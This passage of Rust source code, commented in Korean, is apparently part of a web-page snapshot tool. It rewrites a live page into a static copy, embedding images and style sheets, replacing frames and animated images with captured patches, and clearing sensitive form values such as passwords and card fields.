            base64::Engine::decode(&base64::engine::general_purpose::STANDARD, payload.chars().filter(|c| !c.is_whitespace()).collect::<String>()).ok()?
        } else {
            percent_decode(payload)
        };
        let mime = sniff(&body)?;
        if mime == "image/svg+xml" && !svg_safe(&body) {
            return None;
        }
        let id = self.push_media(mime, body)?;
        self.names.insert(whole.to_string(), id.clone());
        Some(id)
    }

    /// 그림 주소가 가리키는 바이트가 움직이는 그림인가(`animated`). 자원으로 담지는 않는다: 조각으로 바뀌는 그림의 원본이 쓰이지 않는 채 복사본에 실리지 않게
    /// `media`보다 먼저 묻는다. 주소를 푸는 길은 `media`와 같고, 그쪽이 담지 못할 주소(없는 자원·모르는 형식)는 None.
    fn moving(&self, raw: &str, base: &Url) -> Option<bool> {
        let raw = raw.trim();
        if starts_ci(raw, "data:") {
            let (meta, payload) = raw.get(5..)?.split_once(',')?;
            if payload.len() > self.budget.saturating_sub(self.total).saturating_mul(2) + 64 {
                return None;
            }
            let body = if meta.to_ascii_lowercase().contains(";base64") {
                base64::Engine::decode(&base64::engine::general_purpose::STANDARD, payload.chars().filter(|c| !c.is_whitespace()).collect::<String>()).ok()?
            } else {
                percent_decode(payload)
            };
            return sniff(&body).map(|_| animated(&body));
        }
        let abs = base.join(raw).ok().filter(|u| matches!(u.scheme(), "http" | "https"))?;
        let p = self.parts.get(&norm_url(abs.as_str()))?;
        sniff(&p.body).map(|_| animated(&p.body))
    }

    fn blank_id(&mut self) -> String {
        if let Some(b) = &self.blank {
            return b.clone();
        }
        // 투명 1x1 PNG
        let png = base64::Engine::decode(&base64::engine::general_purpose::STANDARD, "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII=").unwrap_or_default();
        self.total += png.len();
        self.files.push(Resource { id: "b0".into(), mime: "image/png", bytes: png });
        self.blank = Some("b0".into());
        "b0".into()
    }
}

fn percent_decode(s: &str) -> Vec<u8> {
    let b = s.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let mut i = 0;
    while i < b.len() {
        if b[i] == b'%' && i + 2 < b.len() + 0 {
            if let (Some(h), Some(l)) = ((b[i + 1] as char).to_digit(16), b.get(i + 2).and_then(|c| (*c as char).to_digit(16))) {
                out.push((h * 16 + l) as u8);
                i += 3;
                continue;
            }
        }
        out.push(b[i]);
        i += 1;
    }
    out
}

impl UrlMap for Res<'_> {
    fn media(&mut self, raw: &str, base: &Url) -> Option<String> {
        let raw = raw.trim();
        if raw.is_empty() {
            return None;
        }
        // 문서 안 조각 참조(`url(#a)`)는 자원이 아니다: 호출한 쪽이 그대로 둔다
        if raw.starts_with('#') {
            return None;
        }
        if starts_ci(raw, "data:") {
            return self.from_data_url(raw);
        }
        let abs = base.join(raw).ok()?;
        if !matches!(abs.scheme(), "http" | "https") {
            return None;
        }
        let key = norm_url(abs.as_str());
        if let Some(n) = self.names.get(&key) {
            return Some(n.clone());
        }
        let Some(p) = self.parts.get(&key).copied() else {
            self.missing(abs.as_str());
            return None;
        };
        let Some(mime) = sniff(&p.body) else {
            self.missing(abs.as_str());
            return None;
        };
        if mime == "image/svg+xml" && !svg_safe(&p.body) {
            self.missing(abs.as_str());
            return None;
        }
        let id = self.push_media(mime, p.body.clone())?;
        self.names.insert(key, id.clone());
        Some(id)
    }

    fn stylesheet(&mut self, abs: &Url) -> Option<String> {
        let p = self.parts.get(&norm_url(abs.as_str())).copied()?;
        self.css_total += p.body.len();
        if self.css_total > self.budget {
            self.over_budget = true;
            return None;
        }
        Some(String::from_utf8_lossy(&p.body).into_owned())
    }

    fn blank(&mut self) -> String {
        self.blank_id()
    }
}

struct Walker<'a, 'p> {
    dom: &'a Dom,
    src: &'a Source<'a>,
    res: Res<'a>,
    out: String,
    /// 스타일 요소(또는 스타일시트 링크)의 노드 → 만든 CSS 자원 id(비면 그 스타일은 버린다)
    css_of: HashMap<Id, Option<String>>,
    css_files: Vec<Resource>,
    /// 스타일이 선택자로 쓰는 `data-` 속성 이름과 그 선택자가 값을 견주는 방식
    data_names: HashMap<String, DataUse>,
    /// `id` → 그 id를 가진 요소들(`aria-labelledby`·`aria-controls`를 풀 때)
    ids: HashMap<String, Vec<Id>>,
    /// 비밀 값을 고르는 위젯이 `aria-controls`·`aria-owns`·`aria-activedescendant`로 가리키는 요소: 문서 어디에 있든 그 안은 비밀 위젯 안과 같게 다룬다
    secret_roots: HashSet<Id>,
    scrolls: Vec<(i64, i64)>,
    stats: Stats,
    limits: Limits,
    fail: Option<Failure>,
    /// 문서 시작 표지를 이미 내보냈다
    doctype: bool,
    /// 멈춤 스타일(`FREEZE_CSS`)의 CSS 자원 id.
    freeze_css: String,
    /// 애니메이션 표지의 규칙(`[data-tr-pa="k"]::before{…}`·`[data-tr-an="n"]{…}`). 다 걸은 뒤 멈춤 스타일의 같은 계층에 덧붙인다.
    /// 시작 시각은 자리 잡는 동안에만 걸리는 규칙으로(`settle_rule`), 스크립트 애니메이션의 지금 값은 늘 걸리는 규칙으로 둔다.
    pseudo_rules: String,
    pseudo_n: usize,
    /// 기준 화면에서 조각을 오려 주는 쪽(없으면 조각 없이 예전처럼 빈 상자).
    patcher: Option<&'p mut dyn Patcher>,
    /// 문서를 걷기 전에 먼저 만든 프레임·비디오·캔버스의 조각(요소 노드 → 조각, `prepare_patches`).
    box_patches: HashMap<Id, patch::Patch>,
}

#[derive(Clone, Copy)]
struct Ctx {
    depth: usize,
    /// 비밀 값을 고르는 `<select>`(자동완성이 카드 정보이거나 이름이 비밀 칸을 가리킨다) 안이다: 선택 상태와 옵션 값을 남기지 않는다. 그림자 루트 안도 같다.
    secret_select: bool,
}

fn count(map: &mut BTreeMap<String, usize>, key: &str) {
    *map.entry(key.to_string()).or_default() += 1;
}

/// 크기 속성 값(`"96"`, `"96px"`)을 px 수로.
fn px(v: Option<&str>) -> Option<f64> {
    let v = v?.trim();
    v.strip_suffix("px").unwrap_or(v).parse::<f64>().ok().filter(|n| n.is_finite() && *n >= 0.0 && *n < 100_000.0)
}

impl<'a, 'p> Walker<'a, 'p> {
    fn drop_el(&mut self, name: &str) {
        count(&mut self.stats.dropped_elements, name);
    }

    fn drop_attr(&mut self, name: &str) {
        let key = if name.starts_with("on") { "on*" } else { name };
        count(&mut self.stats.dropped_attrs, key);
    }

    // ---- 비밀 판정: 값을 지우는 쪽(입력 칸)과 선택 상태를 지우는 쪽(위젯)이 같은 판정을 쓴다 ----

    /// 칸이 무엇인지 알리는 글: 안내 글(`placeholder`), `aria-label`, `aria-labelledby`가 가리키는 요소의 글. 사용자에게 보이는 이름이라 이름·id처럼 비밀 칸을 가리킬 수 있다.
    fn hint(&self, e: &El) -> String {
        let mut h = String::new();
        for a in ["placeholder", "aria-label"] {
            if let Some(v) = e.attr(a) {
                h.push_str(v);
                h.push(' ');
            }
        }
        for tok in e.attr("aria-labelledby").unwrap_or("").split_whitespace().take(8) {
            for &t in self.ids.get(tok).into_iter().flatten().take(2) {
                if let Some(r) = self.dom.el(t) {
                    if let Some(l) = r.attr("aria-label") {
                        h.push_str(l);
                        h.push(' ');
                    }
                }
                deep_text(self.dom, t, &mut h, 0);
                h.push(' ');
            }
        }
        h
    }

    /// 이 요소가 비밀 값을 담거나 고르는가: 글자를 받는 입력 칸(종류·자동완성·이름·id·안내 글), `<select>`와 목록 상자·콤보 상자·라디오 묶음·슬라이더 역할의 위젯(자동완성·이름·id·안내 글).
    /// 입력 칸의 값을 지우는 쪽(`input`)과 위젯 안의 선택 상태를 지우는 쪽(`attrs`·`element`)이 모두 이 판정을 쓴다.
    fn secret_el(&self, e: &El, name: &str) -> bool {
        if e.ns != Ns::Html {
            return false;
        }
        let ac = e.attr("autocomplete").unwrap_or("");
        if name == "input" {
            let t = e.attr("type").unwrap_or("text").to_ascii_lowercase();
            // 이름·id·안내 글로 비밀 칸을 가리는 것은 글자를 받는 칸에만 건다(단추의 `value`는 글자표다. 동결 때 읽기 `sens`와 같은 구분)
            let texty = matches!(t.as_str(), "text" | "search" | "email" | "url" | "tel" | "number" | "password");
            if !texty {
                return controls::sensitive_field(&t, ac, "", "", "");
            }
            if controls::sensitive_field(&t, ac, e.attr("name").unwrap_or(""), e.attr("id").unwrap_or(""), "") {
                return true;
            }
            return controls::sensitive_text(&self.hint(e));
        }
        let role = e.attr("role").unwrap_or("").to_ascii_lowercase();
        let widget = name == "select" || matches!(role.as_str(), "listbox" | "combobox" | "radiogroup" | "spinbutton" | "slider" | "menu" | "tablist");
        widget && (controls::sensitive_field("select", ac, e.attr("name").unwrap_or(""), e.attr("id").unwrap_or(""), "") || controls::sensitive_text(&self.hint(e)))
    }

    /// 문서를 한 번 훑어 `id` 색인을 만들고, 비밀 위젯이 가리키는 요소(`aria-controls`·`aria-owns`·`aria-activedescendant`)를 모은다.
    /// 콤보 상자의 목록은 문서 다른 곳에 붙고 `aria-controls`로만 이어지는 일이 많아, DOM 자손만 따라서는 그 안의 `aria-selected`가 남는다.
    fn index_secrets(&mut self) {
        let dom = self.dom;
        for id in 0..dom.len() {
            if let Some(i) = dom.el(id).and_then(|e| e.attr("id")).filter(|i| !i.is_empty()) {
                self.ids.entry(i.to_string()).or_default().push(id);
            }
        }
        let mut roots = HashSet::new();
        for id in 0..dom.len() {
            let Some(e) = dom.el(id) else { continue };
            if !self.secret_el(e, &e.name) {
                continue;
            }
            for a in ["aria-controls", "aria-owns", "aria-activedescendant"] {
                for tok in e.attr(a).unwrap_or("").split_whitespace().take(16) {
                    roots.extend(self.ids.get(tok).into_iter().flatten().copied());
                }
            }
        }
        self.secret_roots = roots;
    }

    /// 프레임·객체·비디오·캔버스의 조각을 문서를 걷기 전에 모두 만든다. 읽은 캔버스는 그 그림을 쓰되, 읽은 그림이 통째로 투명하면(WebGL은 그린 뒤 버퍼가 비워진다) 조각을 쓴다.
    /// 먼저 만드는 까닭: 조각 수·바이트 한도(`patch::Raster`)는 움직이는 그림의 장면 조각(`animated_img`)과 함께 쓰므로, 문서 차례대로 만들면 앞쪽의 작은 움직이는 그림들
    /// (스티커 목록)이 한도를 다 써 뒤의 지도가 빈 상자로 남고 검증에 떨어졌다. 움직이는 그림은 원본을 담는 길이 있지만 프레임은 조각 말고는 빈 상자뿐이다.
    /// 만든 조각의 바이트는 자원 한도에서 미리 잡아 둔다(`Res::reserved`, 장면 조각이 그 몫을 쓰지 않게).
    fn prepare_patches(&mut self) {
        let dom = self.dom;
        let Some(patcher) = self.patcher.as_deref_mut() else { return };
        for id in 0..dom.len() {
            let Some(e) = dom.el(id) else { continue };
            if !matches!(e.ns, Ns::Html) || !PATCHABLE.contains(&e.name.as_str()) {
                continue;
            }
            let Some(b) = e.attr("data-tr-pt").and_then(PatchBox::parse) else { continue };
            let read = e.attr("data-tr-cv").filter(|_| e.name == "canvas");
            if !read.is_none_or(|d| data_url_bytes(d).is_some_and(|b| patch::all_transparent(&b))) {
                continue;
            }
            if let Some(p) = patcher.patch(&b) {
                self.res.reserved += p.webp.len();
                self.box_patches.insert(id, p);
            }
        }
    }

    // ---- 1단계: 스타일 ----

    /// 모든 `<style>`과 스타일시트 `<link>`를 CSS 자원으로 바꾸고, 선택자가 쓰는 `data-` 속성 이름을 모은다.
    fn prepare_styles(&mut self) {
        for id in 0..self.dom.len() {
            let Some(e) = self.dom.el(id) else { continue };
            let is_style = e.name == "style" && matches!(e.ns, Ns::Html | Ns::Svg);
            let is_link = e.ns == Ns::Html && e.name == "link";
            if !is_style && !is_link {
                continue;
            }
            let (text, base) = if is_style {
                // CSS 객체 모델로만 넣은 규칙을 가진 `<style>`은 동결 때 읽은 살아 있는 규칙을 쓴다(글에는 그 규칙이 없다)
                let live = e.attr("data-tr-css").and_then(|i| i.parse::<usize>().ok()).and_then(|i| self.src.live_css.get(i));
                (live.cloned().unwrap_or_else(|| self.dom.text_of(id)), self.src.base.clone())
            } else {
                let rel = e.attr("rel").unwrap_or("").to_ascii_lowercase();
                let rels: Vec<&str> = rel.split_whitespace().collect();
                if !rels.contains(&"stylesheet") || rels.contains(&"alternate") || e.attr("disabled").is_some() {
                    continue;
                }
                let href = e.attr("href").unwrap_or("");
                let Some(abs) = self.src.base.join(href).ok().filter(|u| matches!(u.scheme(), "http" | "https")) else {
                    self.css_of.insert(id, None);
                    continue;
                };
                match self.res.stylesheet(&abs) {
                    Some(t) => (t, abs),
                    None => {
                        self.res.missing(abs.as_str());
                        self.css_of.insert(id, None);
                        continue;
                    }
                }
            };
            if text.trim().is_empty() {
                self.css_of.insert(id, None);
                continue;
            }
            let out = defined_rewrite(css::rewrite(&text, &base, 0, &mut self.res), self.src.defined);
            collect_data_names(&out, &mut self.data_names);
            let cid = format!("c{}", self.css_files.len());
            self.css_files.push(Resource { id: cid.clone(), mime: "text/css", bytes: out.into_bytes() });
            self.css_of.insert(id, Some(cid));
        }
    }

    // ---- 2단계: 문서 ----

    fn walk(&mut self, id: Id, ctx: Ctx) {
        if self.fail.is_some() {
            return;
        }
        if ctx.depth > self.limits.max_depth {
            self.fail = Some(Failure::TooDeep);
            return;
        }
        match &self.dom.node(id).kind {
            Kind::Document => {
                for c in self.dom.node(id).children.clone() {
                    self.walk(c, ctx);
                }
            }
            Kind::Doctype | Kind::Skipped => {}
            Kind::Text(t) => esc_text(t, &mut self.out),
            Kind::Element(_) => {
                let ctx = if self.secret_roots.contains(&id) { Ctx { secret_select: true, ..ctx } } else { ctx };
                self.element(id, ctx)
            }
        }
    }

    fn children(&mut self, id: Id, ctx: Ctx) {
        let ctx = Ctx { depth: ctx.depth + 1, ..ctx };
        for c in self.dom.node(id).children.clone() {
            self.walk(c, ctx);
        }
    }

    fn open(&mut self, name: &str, attrs: &str) {
        self.out.push('<');
        self.out.push_str(name);
        self.out.push_str(attrs);
        self.out.push('>');
    }

    fn element(&mut self, id: Id, ctx: Ctx) {
        let dom = self.dom;
        let e = dom.el(id).expect("element");
        match e.ns {
            Ns::Math | Ns::Other => {
                self.drop_el(&e.name);
                return;
            }
            Ns::Svg => return self.svg_element(id, e, ctx),
            Ns::Html => {}
        }
        let name = e.name.as_str();
        // 안쪽을 담지 못하는 요소는 기준 화면에서 오린 조각이 먼저다(조각은 걷기 전에 만들어 두었다: `prepare_patches`)
        if PATCHABLE.contains(&name) && self.patched(id, e, name) {
            return;
        }
        if BOX_ELEMENTS.contains(&name) && !(name == "canvas" && e.attr("data-tr-cv").is_some()) {
            return self.boxed(e, name);
        }
        if DROP_SUBTREE.contains(&name) {
            self.drop_el(name);
            return;
        }
        match name {
            "head" => {
                self.open("head", "");
                self.out.push_str("<meta charset=\"utf-8\"><meta name=\"referrer\" content=\"no-referrer\">");
                self.out.push_str(&format!("<link rel=\"stylesheet\" href=\"{}\">", self.freeze_css));
                self.children(id, ctx);
                self.out.push_str("</head>");
            }
            "title" => {
                self.open("title", "");
                let t = dom.text_of(id);
                let t = t.trim();
                esc_text(t, &mut self.out);
                self.out.push_str("</title>");
            }
            "meta" => {
                let n = e.attr("name").unwrap_or("").to_ascii_lowercase();
                if e.attr("http-equiv").is_none() && n == "color-scheme" {
                    let attrs = format!(" name=\"color-scheme\" content=\"{}\"", esc_attr(e.attr("content").unwrap_or("")));
                    self.open("meta", &attrs);
                } else {
                    self.drop_el("meta");
                }
            }
            "style" | "link" => {
                match self.css_of.get(&id).cloned().flatten() {
                    Some(cid) => {
                        let media = e.attr("media").filter(|m| !m.is_empty()).map(|m| format!(" media=\"{}\"", esc_attr(m))).unwrap_or_default();
                        self.out.push_str(&format!("<link rel=\"stylesheet\" href=\"{cid}\"{media}>"));
                    }
                    None => self.drop_el(if name == "link" { "link[other]" } else { "style[empty]" }),
                }
            }
            "template" => {
                let mode = e.attr("shadowrootmode").map(|m| m.to_ascii_lowercase());
                if matches!(mode.as_deref(), Some("open") | Some("closed")) {
                    self.stats.shadow_roots += 1;
                    self.open("template", " shadowrootmode=\"open\"");
                    // 문서의 스타일은 그림자 루트 안에 닿지 않는다: 애니메이션을 끄는 스타일을 루트마다 건다
                    self.out.push_str(&format!("<link rel=\"stylesheet\" href=\"{}\">", self.freeze_css));
                    self.children(id, ctx);
                    self.out.push_str("</template>");
                } else {
                    self.drop_el("template");
                }
            }
            "video" => self.video(e),
            "textarea" => {
                // 글은 남기지 않는다(`controls::sensitive_field`가 아니라 모든 `<textarea>`: 입력 중이던 글이 복사본에 남지 않게)
                self.stats.scrubbed_values += 1;
                let attrs = self.attrs(e, ctx, "textarea");
                self.open("textarea", &attrs);
                self.out.push_str("</textarea>");
            }
            "input" => self.input(e, ctx),
            "canvas" => {
                // 읽은 그림(`data-tr-cv`)으로 바꾼다
                let src = e.attr("data-tr-cv").and_then(|d| self.res.from_data_url(d));
                match src {
                    Some(rid) => {
                        self.stats.canvases += 1;
                        let attrs = self.attrs(e, ctx, "img");
                        self.open("img", &format!("{attrs} src=\"{rid}\""));
                    }
                    None => self.boxed(e, "canvas"),
                }
            }
            "img" => self.img(e, ctx),
            "a" => {
                let attrs = self.attrs(e, ctx, name);
                self.open(name, &attrs);
                self.children(id, ctx);
                self.out.push_str("</a>");
            }
            "pre" | "listing" => {
                let attrs = self.attrs(e, ctx, name);
                self.open("pre", &attrs);
                // 구문 분석기는 `<pre>` 바로 뒤의 첫 줄바꿈을 버린다: 글이 줄바꿈으로 시작하면 하나를 더 둬 같은 글이 되게 한다
                if dom.node(id).children.first().is_some_and(|c| matches!(&dom.node(*c).kind, Kind::Text(t) if t.starts_with('\n'))) {
                    self.out.push('\n');
                }
                self.children(id, ctx);
                self.out.push_str("</pre>");
            }
            "html" | "body" => {
                let mut attrs = self.attrs(e, ctx, name);
                if name == "html" {
                    // 복사본은 자리 잡는 동안 동결 때의 화면 그대로 열린다(`FREEZE_CSS`). 보이는 복사본은 입력 기록이 자리를 잡으면 이 표지를 거둔다
                    attrs.push_str(" data-tr-settle=\"\"");
                }
                if name == "html" && !self.doctype {
                    self.doctype = true;
                    // 살아 있던 문서와 같은 배치 방식으로 연다(호환 방식의 옛 페이지에 표준 선언을 붙이면 그림 줄 높이 같은 것이 달라져 배치가 어긋난다)
                    self.out.push_str(match self.dom.mode {
                        Mode::Standards => "<!doctype html>",
                        Mode::LimitedQuirks => "<!doctype html public \"-//W3C//DTD XHTML 1.0 Transitional//EN\">",
                        Mode::Quirks => "",
                    });
                }
                self.open(name, &attrs);
                self.children(id, ctx);
                self.out.push_str(&format!("</{name}>"));
            }
            _ if HTML_OK.contains(&name) || name.contains('-') => {
                let attrs = self.attrs(e, ctx, name);
                self.open(name, &attrs);
                if !is_void(name) {
                    // 비밀 값을 고르는 선택 상자는 안쪽 옵션이 선택 상태를 남기지 않게 알린다
                    let inner = if self.secret_el(e, name) {
                        Ctx { secret_select: true, ..ctx }
                    } else {
                        ctx
                    };
                    self.children(id, inner);
                    self.out.push_str(&format!("</{name}>"));
                }
            }
            _ => {
                // 모르는 요소: 요소만 풀고 내용은 남긴다(그 요소가 하던 일은 하지 않는다)
                self.drop_el(name);
                self.children(id, ctx);
            }
        }
    }

    /// 안쪽을 지우고 같은 크기의 빈 상자로 바꾼다(프레임·객체·읽을 수 없는 캔버스). 크기와 `display`는 동결 때 살아 있는 문서에서 잰 값(`data-tr-box`).
    fn boxed(&mut self, e: &El, name: &str) {
        self.stats.boxes += 1;
        self.drop_el(name);
        let (display, w, h) = box_of(e);
        let base = style_of(e, self);
        let size = match (w, h) {
            (Some(w), Some(h)) => format!("width:{w}px;height:{h}px;"),
            (Some(w), None) => format!("width:{w}px;"),
            (None, Some(h)) => format!("height:{h}px;"),
            _ => String::new(),
        };
        let attrs = self.global_attrs(e, false, false);
        let fill = self.box_fill(e);
        let style = self.pinned_style(e, &format!("{base}display:{display};box-sizing:border-box;{size}{fill}"));
        self.out.push_str(&format!("<tr-box{attrs}{}{style}></tr-box>", frame_mark(name)));
    }

    /// 빈 상자(프레임, 담지 못한 `blob:` 그림)에 덧붙일 바탕. 살아 있는 페이지에서 요소 자신의 바탕은 안쪽 문서나 그림에 가려 보이지 않았을 수 있다:
    /// 기준 화면 밖에서 그 상자를 찍어 봤으면(`Source::fills`) 그때 보인 한 가지 색으로 칠하고(페이지 바탕과 같았으면 칠하지 않아 바탕을 비쳐 보인다),
    /// 찍어 보지 않은 상자(작다, 기준 화면 안이다)는 요소 자신의 바탕을 그대로 둔다(작은 배지 프레임은 제 바탕이 보이는 색이다).
    fn box_fill(&self, e: &El) -> String {
        let Some(key) = e.attr("data-tr-bk") else { return String::new() };
        match self.src.fills.iter().find(|(k, _)| k == key) {
            Some((_, Some([r, g, b]))) => format!("background:rgb({r},{g},{b})!important;"),
            Some((_, None)) => "background:none!important;".to_string(),
            None => String::new(),
        }
    }

    /// 기준 화면에서 오린 조각을 배경으로 단 상자로 바꾼다(`patch`). 크기·`display`는 빈 상자와 같고, 그림은 테두리까지 덮는다(요소의 테두리도 기준 화면에 찍혀 있다).
    /// 일부만 담겼으면 그 부분만 제자리에 놓인다. 조각을 못 만들면 false(부른 쪽이 예전 길로 간다).
    fn patched(&mut self, id: Id, e: &El, name: &str) -> bool {
        let Some(b) = e.attr("data-tr-pt").and_then(PatchBox::parse) else { return false };
        let Some(p) = self.box_patches.remove(&id) else { return false };
        self.res.reserved = self.res.reserved.saturating_sub(p.webp.len());
        let Some(rid) = self.res.push_media("image/webp", p.webp) else { return false };
        self.stats.patched += 1;
        if p.plan.coverage < 0.999 {
            self.stats.patched_partly += 1;
        }
        self.drop_el(name);
        let (display, _, _) = box_of(e);
        let base = style_of(e, self);
        let attrs = self.global_attrs(e, false, false);
        let n = |v: f64| format!("{}", (v * 100.0).round() / 100.0);
        let (pl, w, h) = (p.plan, n(b.w), n(b.h));
        let style = self.pinned_style(
            e,
            &format!(
                "{base}display:{display};box-sizing:border-box;width:{w}px;height:{h}px;background:url({rid}) {}px {}px/{}px {}px no-repeat border-box!important;border-color:transparent!important",
                n(pl.ox),
                n(pl.oy),
                n(pl.w),
                n(pl.h)
            ),
        );
        self.out.push_str(&format!("<tr-box{attrs}{}{style}></tr-box>", frame_mark(name)));
        true
    }

    /// 움직이는 그림(`animated`)은 복사본에서 첫 장면부터 다시 돌아 동결 때 보이던 장면과 다르다(실측: GitHub README의 데모 WebP가 아래쪽에서 다른 장면이라 전체 페이지 비교에 떨어졌다).
    /// 기준 화면에 통째로 담겼으면 그 자리를 오린 조각을 테두리 상자의 배경으로 깔고(조각으로 바꾼 프레임과 같은 그림, `patched`), 그림은 원본의 고유 크기를 가진 빈 SVG로 둔다(`Res::holder_id`).
    /// `<img>` 요소와 페이지의 크기 규칙은 그대로 남는다: 그림을 고르는 선택자(여백·세로 정렬·띄우기)가 살아 있던 문서처럼 맞고, `max-width:100%; height:auto`인 그림은
    /// 창을 좁히거나 확대하면 살아 있던 그림처럼 원래 비율로 줄어든다. 조각은 상자를 따라 늘고 준다(`100% 100%`): 동결 때의 크기에서는 화소가 그대로 맞는다.
    /// 배경과 테두리 색 선언만 페이지의 `style` 뒤에 `!important`로 붙인다(테두리도 기준 화면에 찍혀 있다).
    /// 자리 표지·고유 크기가 없거나, 일부만 담겼거나, 조각을 못 만들었거나 자원 한도에 걸리면 false(부른 쪽이 원본 움직이는 그림을 예전처럼 담는다).
    fn animated_img(&mut self, e: &El, ctx: Ctx) -> bool {
        let Some(b) = e.attr("data-tr-pt").and_then(PatchBox::parse) else { return false };
        let Some((nw, nh)) = e.attr("data-tr-nat").and_then(natural_size) else { return false };
        let Some(p) = self.patcher.as_deref_mut().and_then(|r| r.whole(&b)) else { return false };
        let Some(rid) = self.res.push_still(p.webp) else { return false };
        self.stats.patched += 1;
        let holder = self.res.holder_id(nw, nh);
        let attrs = remove_attr(&remove_attr(&self.attrs(e, ctx, "img"), "style"), "data-tr-st");
        let base = style_of(e, self);
        let style = self.pinned_style(e, &format!("{base}background:url({rid}) 0 0/100% 100% no-repeat border-box!important;border-color:transparent!important"));
        self.open("img", &format!("{attrs}{style} src=\"{holder}\""));
        true
    }

    fn video(&mut self, e: &El) {
        let (display, w, h) = box_of(e);
        let poster = e.attr("poster").and_then(|p| {
            let b = self.src.base.clone();
            self.res.media(p, &b)
        });
        let base = style_of(e, self);
        let size = format!("{}{}", w.map(|w| format!("width:{w}px;")).unwrap_or_default(), h.map(|h| format!("height:{h}px;")).unwrap_or_default());
        let attrs = self.global_attrs(e, false, false);
        let poster = poster.map(|p| format!(" poster=\"{p}\"")).unwrap_or_default();
        let controls = if e.attr("controls").is_some() { " controls" } else { "" };
        self.stats.boxes += 1;
        self.out.push_str(&format!("<video{attrs}{poster}{controls} style=\"{}display:{display};{size}\"></video>", esc_attr(&base)));
    }

    fn input(&mut self, e: &El, ctx: Ctx) {
        let t = e.attr("type").unwrap_or("text").to_ascii_lowercase();
        if t == "hidden" {
            self.drop_el("input[hidden]");
            return;
        }
        // 값을 지울지는 위젯의 나머지 비밀 상태와 같은 판정(`secret_el`)이 정한다
        let secret = self.secret_el(e, "input");
        let mut attrs = self.attrs(e, ctx, "input");
        if secret {
            // 값을 남기지 않는다
            self.stats.scrubbed_values += 1;
            attrs = remove_attr(&attrs, "value");
        }
        if t == "image" {
            // 보내기 단추 그림(src)은 쓰지 않는다: 일반 단추로
            attrs = remove_attr(&attrs, "type");
            attrs.push_str(" type=\"button\"");
        }
        self.open("input", &attrs);
    }

    fn img(&mut self, e: &El, ctx: Ctx) {
        let base = self.src.base.clone();
        // 동결 때 브라우저가 고른 주소(`currentSrc`)가 먼저, 없으면 `src`, 그것도 없으면 첫 `srcset` 후보
        let first_set = e.attr("srcset").and_then(|s| s.split(',').next().and_then(|c| c.split_whitespace().next().map(String::from)));
        let candidates = [e.attr("data-tr-src").map(String::from), e.attr("src").map(String::from), first_set];
        // 기준 화면이 담은 움직이는 그림은 동결 때 보이던 장면을 오린 조각으로 둔다(`animated_img`). 고르는 차례는 아래 `media`와 같다
        if e.attr("data-tr-pt").is_some()
            && self.patcher.is_some()
            && candidates.iter().flatten().find_map(|c| self.res.moving(c, &base)) == Some(true)
            && self.animated_img(e, ctx)
        {
            return;
        }
        let mut rid = None;
        for c in candidates.iter().flatten() {
            if let Some(r) = self.res.media(c, &base) {
                rid = Some(r);
                break;
            }
        }
        let attrs = self.attrs(e, ctx, "img");
        match rid {
            Some(r) => self.open("img", &format!("{attrs} src=\"{r}\"")),
            None => {
                // 받아 두지 못한 그림(화면 밖 지연 로딩 등): 투명 1x1이 자리를 그대로 지킨다(깨진 그림 표시가 없다)
                self.drop_attr("src(missing)");
                let b = self.res.blank_id();
                // 아직 불러오지 않은 그림의 높이는 `width`·`height` 속성의 비율이 정한다(`aspect-ratio: auto`는 불러온 그림이 없을 때만 속성의 비율을 쓴다).
                // 1x1 그림이 들어가면 정사각형이 되어 `height:auto`인 그림 상자(위키백과 썸네일)가 살아 있던 문서보다 몇백 픽셀 커지므로, 속성의 비율을 그대로 적는다
                let attrs = match attr_ratio(e) {
                    Some(r) => with_style_prefix(&attrs, &format!("aspect-ratio:{r};")),
                    None => attrs,
                };
                // 동결 때 그려져 있던 `blob:` 그림은 그 그림이 요소의 바탕을 덮고 있었다: 찍어 본 상자면 그때 보인 색으로 칠한다(프레임의 빈 상자와 같다, `box_fill`)
                let fill = self.box_fill(e);
                let attrs = if fill.is_empty() { attrs } else { with_style_prefix(&attrs, &fill) };
                self.open("img", &format!("{attrs} src=\"{b}\""));
            }
        }
    }

    fn svg_element(&mut self, id: Id, e: &El, ctx: Ctx) {
        let name = e.name.as_str();
        if !SVG_OK.contains(&name) {
            self.drop_el(&format!("svg:{name}"));
            return;
        }
        if name == "style" {
            // 이미 `c0` 같은 CSS 자원이 됐다. 그 자리에서 링크로 건다: 스타일시트의 적용 차례는 문서 안의 자리 차례라 살아 있던 페이지와 같고, 형제 요소의 수도 같다
            // (`<svg>` 앞에 걸면 `button > svg:first-child` 같은 선택자가 맞지 않게 된다). SVG 안에는 HTML `<link>`를 둘 수 없으므로 HTML이 들어갈 수 있는
            // 그려지지 않는 설명 요소(`<desc>`) 안에 둔다(구문 분석기가 그 안의 `<link>`는 HTML 요소로 만든다). 자원이 없는 빈 스타일도 빈 설명 요소로 자리를 지킨다
            let link = match self.css_of.get(&id).cloned().flatten() {
                Some(cid) => {
                    let media = e.attr("media").filter(|m| !m.is_empty()).map(|m| format!(" media=\"{}\"", esc_attr(m))).unwrap_or_default();
                    format!("<link rel=\"stylesheet\" href=\"{cid}\"{media}>")
                }
                None => String::new(),
            };
            self.out.push_str(&format!("<desc>{link}</desc>"));
            return;
        }
        if name == "a" {
            // 링크 동작 없이 내용만
            self.drop_el("svg:a");
            self.children(id, ctx);
            return;
        }
        let attrs = self.svg_attrs(e, name);
        let Some(attrs) = attrs else {
            self.drop_el(&format!("svg:{name}"));
            return;
        };
        self.open(&e.raw, &attrs);
        self.children(id, ctx);
        self.out.push_str(&format!("</{}>", e.raw));
    }

    // ---- 속성 ----

    /// 모든 요소에 허용하는 속성(`id`·`class`·… `aria-*`·스타일에 쓰이는 `data-*`)과 `style`. 요소마다 다른 속성은 `attrs`가 더한다.
    /// `secret`: 비밀 값을 고르는 위젯(`secret_widget`)이거나 그 안이다. 고른 값을 알리는 `aria-selected`·`aria-valuenow` 같은 상태 속성은 남기지 않는다(`ARIA_STATE`).
    fn global_attrs(&mut self, e: &El, with_style: bool, secret: bool) -> String {
        let mut out = String::new();
        // `style` 속성이 없어도 애니메이션의 지금 값이 있으면 `style`을 단다
        if with_style && e.attr("style").is_none() {
            if let Some(s) = self.raw_style(e) {
                let b = self.src.base.clone();
                let rewritten = css::rewrite(&s, &b, 3, &mut self.res);
                out.push_str(&format!(" style=\"{}\"", esc_attr(&rewritten)));
            }
        }
